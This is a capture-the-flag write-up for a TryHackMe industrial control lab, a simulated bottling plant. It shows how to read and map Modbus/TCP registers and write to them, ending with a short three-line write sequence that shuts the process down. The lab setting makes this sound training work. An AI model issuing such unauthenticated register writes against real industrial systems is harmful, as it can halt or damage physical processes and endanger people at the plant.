# Attacking ICS Plant #1

**Room:** https://tryhackme.com/room/attackingics1 · **Difficulty:** Easy · **Points:** 720 · **Tasks:** 5
**Solved:** 2026-12-11 · **Flags:** redacted by design (see the repo README)

## TL;DR

A bottling plant exposed over **Modbus/TCP (502)** plus a web HMI. The room is about reading the
register map and then writing to it — Modbus has no authentication at all.

## Recon

```
python scripts/modbus_tcp.py --host <ip> --read 1 16
[1, 0, 1, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 1]
```

Watching the values for a few seconds shows two alternating states:

```
[1,0,1,0,...]  roller moving
[0,1,0,1,...]  bottle filling
```

## Walkthrough

### 1. Map the registers

| Reg | Role | 0 | 1 |
|---|---|---|---|
| 1 | bottle sensor (green) | away from nozzle | under the nozzle |
| 2 | water level sensor (red) | not full | full |
| 3 | roller actuator | stopped | spinning |
| 4 | nozzle actuator | closed | open |
| 16 | plant start/stop | off | on |

Only register **16** is constant, so it is the "plant state" flag; 1↔3 and 2↔4 move together.

### 2. Confirm the semantics

Writing to a register and watching the HMI/registers proves the mapping without guessing:

```
python scripts/modbus_tcp.py --host <ip> --write 4 1
```

### 3. The attack is trivial by design

```
write_register(3, 0); write_register(4, 0); write_register(16, 0)   # shutdown
```

No auth, no session, no integrity check: any host that reaches 502 can drive the process.

## Answers (redacted)

| # | Question | Answer | How it was obtained |
|---|---|---|---|
| 1 | phases / sensors / actuators | `████` | task text + HMI |
| 2 | registers counted by `discovery.py` | `████` | `read 1 16` |
| 3 | registers that keep changing | `████` | `--watch` |
| 4 | min / max observed | `████` | `--watch` |
| 5 | register holding its value | `████` | constant in `--watch` |
| 6 | registers set to 1 while filling / moving | `████` | state snapshots |
| 7 | sensor colours | `████` | HMI legend |
| 8 | nozzle register | `████` | `set_registry.py` write + observe |

## Lessons

- Build the smallest possible protocol client when the room's library version is unavailable: the
  MBAP header is 7 bytes and FC 3/6 are enough to read and write.
- Snapshot the registers over time before interpreting them — the "meaning" is in the transitions.